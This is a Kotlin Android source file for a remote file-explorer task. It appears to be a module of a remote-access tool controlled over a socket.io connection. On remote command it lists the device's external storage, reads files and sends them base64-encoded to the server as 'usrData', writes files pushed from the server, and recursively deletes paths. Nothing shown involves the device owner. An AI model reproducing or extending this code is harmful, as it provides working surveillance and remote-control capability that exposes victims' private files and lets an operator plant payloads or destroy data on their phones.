package mr.suraj.tasks

import android.content.Context
import android.os.Build
import android.os.Environment
import android.util.Base64
import android.util.Log
import io.socket.client.Socket
import mr.suraj.utils.Constants
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

class FileExplorerTask(
    private val ctx: Context,
    private val socket: Socket,
    private val action: String, // "list", "download", "upload", "delete"
    private val path: String = "",
    private val fileData: String? = null, // Base64 encoded file data for upload
    private val fileName: String? = null
) : BaseTask(ctx) {

    suspend fun execute() = withContext(Dispatchers.IO) {
        try {
            when (action) {
                "list" -> listFiles()
                "download" -> downloadFile()
                "upload" -> uploadFile()
                "delete" -> deleteFile()
                "tree" -> getDirectoryTree()
                else -> sendError("Unknown action: $action")
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "File explorer error: ${e.message}")
            sendError(e.message ?: "Unknown error")
        }
    }

    private fun listFiles() {
        try {
            val directory = if (path.isEmpty()) {
                getDefaultDirectory()
            } else {
                File(path)
            }

            if (!directory.exists() || !directory.isDirectory) {
                sendError("Directory does not exist: ${directory.absolutePath}")
                return
            }

            val files = directory.listFiles() ?: emptyArray()
            val filesArray = JSONArray()

            files.sortedWith(compareBy({ !it.isDirectory }, { it.name })).forEach { file ->
                val fileInfo = JSONObject().apply {
                    put("name", file.name)
                    put("path", file.absolutePath)
                    put("isDirectory", file.isDirectory)
                    put("size", if (file.isFile) file.length() else 0)
                    put("lastModified", file.lastModified())
                    put("canRead", file.canRead())
                    put("canWrite", file.canWrite())
                    put("isHidden", file.isHidden)
                }
                filesArray.put(fileInfo)
            }

            val data = JSONObject().apply {
                put("dataType", "fileExplorer")
                put("action", "list")
                put("currentPath", directory.absolutePath)
                put("files", filesArray)
                put("totalFiles", files.size)
            }

            socket.emit("usrData", data)
            Log.d(Constants.tag, "File list sent: ${files.size} items")
        } catch (e: Exception) {
            sendError("Error listing files: ${e.message}")
        }
    }

    private fun downloadFile() {
        try {
            val file = File(path)
            
            if (!file.exists() || !file.isFile) {
                sendError("File does not exist: $path")
                return
            }

            if (file.length() > 10 * 1024 * 1024) { // 10MB limit to prevent disconnection
                sendError("File too large: ${file.length()} bytes (max 10MB)")
                return
            }

            val fileInputStream = FileInputStream(file)
            val bytes = ByteArray(file.length().toInt())
            fileInputStream.read(bytes)
            fileInputStream.close()

            val base64Data = Base64.encodeToString(bytes, Base64.NO_WRAP)

            val data = JSONObject().apply {
                put("dataType", "fileExplorer")
                put("action", "download")
                put("fileName", file.name)
                put("filePath", file.absolutePath)
                put("fileSize", file.length())
                put("mimeType", getMimeType(file.name))
                put("fileData", base64Data)
            }

            socket.emit("usrData", data)
            Log.d(Constants.tag, "File downloaded: ${file.name}, size: ${file.length()} bytes")
        } catch (e: Exception) {
            sendError("Error downloading file: ${e.message}")
        }
    }

    private fun uploadFile() {
        try {
            if (fileData == null || fileName == null) {
                sendError("Missing file data or filename")
                return
            }

            val targetDir = if (path.isEmpty()) {
                getDefaultDirectory()
            } else {
                File(path)
            }

            if (!targetDir.exists()) {
                targetDir.mkdirs()
            }

            val targetFile = File(targetDir, fileName)
            val bytes = Base64.decode(fileData, Base64.NO_WRAP)
            
            val fileOutputStream = FileOutputStream(targetFile)
            fileOutputStream.write(bytes)
            fileOutputStream.close()

            val data = JSONObject().apply {
                put("dataType", "fileExplorer")
                put("action", "upload")
                put("fileName", fileName)
                put("filePath", targetFile.absolutePath)
                put("fileSize", targetFile.length())
                put("success", true)
            }

            socket.emit("usrData", data)
            Log.d(Constants.tag, "File uploaded: $fileName to ${targetFile.absolutePath}")
        } catch (e: Exception) {
            sendError("Error uploading file: ${e.message}")
        }
    }

    private fun deleteFile() {
        try {
            val file = File(path)
            
            if (!file.exists()) {
                sendError("File does not exist: $path")
                return
            }

            val deleted = if (file.isDirectory) {
                file.deleteRecursively()
            } else {
                file.delete()
            }

            val data = JSONObject().apply {
                put("dataType", "fileExplorer")
                put("action", "delete")
                put("filePath", path)
                put("success", deleted)
            }

            socket.emit("usrData", data)
            Log.d(Constants.tag, "File deleted: $path, success: $deleted")
        } catch (e: Exception) {
            sendError("Error deleting file: ${e.message}")
        }
    }

    private fun getDirectoryTree() {
        try {
            val roots = JSONArray()

            // External storage
            val externalStorage = Environment.getExternalStorageDirectory()
            if (externalStorage.exists()) {
                roots.put(createTreeNode(externalStorage))
            }

            // App-specific directories
            ctx.getExternalFilesDir(null)?.let { roots.put(createTreeNode(it)) }
            ctx.filesDir?.let { roots.put(createTreeNode(it)) }

            // Additional external storage
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
                ctx.getExternalFilesDirs(null).forEach { dir ->
                    dir?.let { roots.put(createTreeNode(it)) }
                }
            }

            val data = JSONObject().apply {
                put("dataType", "fileExplorer")
                put("action", "tree")
                put("roots", roots)
            }

            socket.emit("usrData", data)
        } catch (e: Exception) {
            sendError("Error getting directory tree: ${e.message}")
        }
    }

    private fun createTreeNode(file: File): JSONObject {
        return JSONObject().apply {
            put("name", file.name.ifEmpty { file.absolutePath })
            put("path", file.absolutePath)
            put("isDirectory", file.isDirectory)
            put("canRead", file.canRead())
        }
    }

    private fun getDefaultDirectory(): File {
        return Environment.getExternalStorageDirectory()
    }

    private fun getMimeType(fileName: String): String {
        return when (fileName.substringAfterLast('.', "").lowercase()) {
            "jpg", "jpeg" -> "image/jpeg"
            "png" -> "image/png"
            "gif" -> "image/gif"
            "pdf" -> "application/pdf"
            "txt" -> "text/plain"
            "mp4" -> "video/mp4"
            "mp3" -> "audio/mpeg"
            "zip" -> "application/zip"
            "apk" -> "application/vnd.android.package-archive"
            else -> "application/octet-stream"
        }
    }

    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "fileExplorer")
            put("action", action)
            put("error", message)
        }
        socket.emit("usrData", data)
    }
}
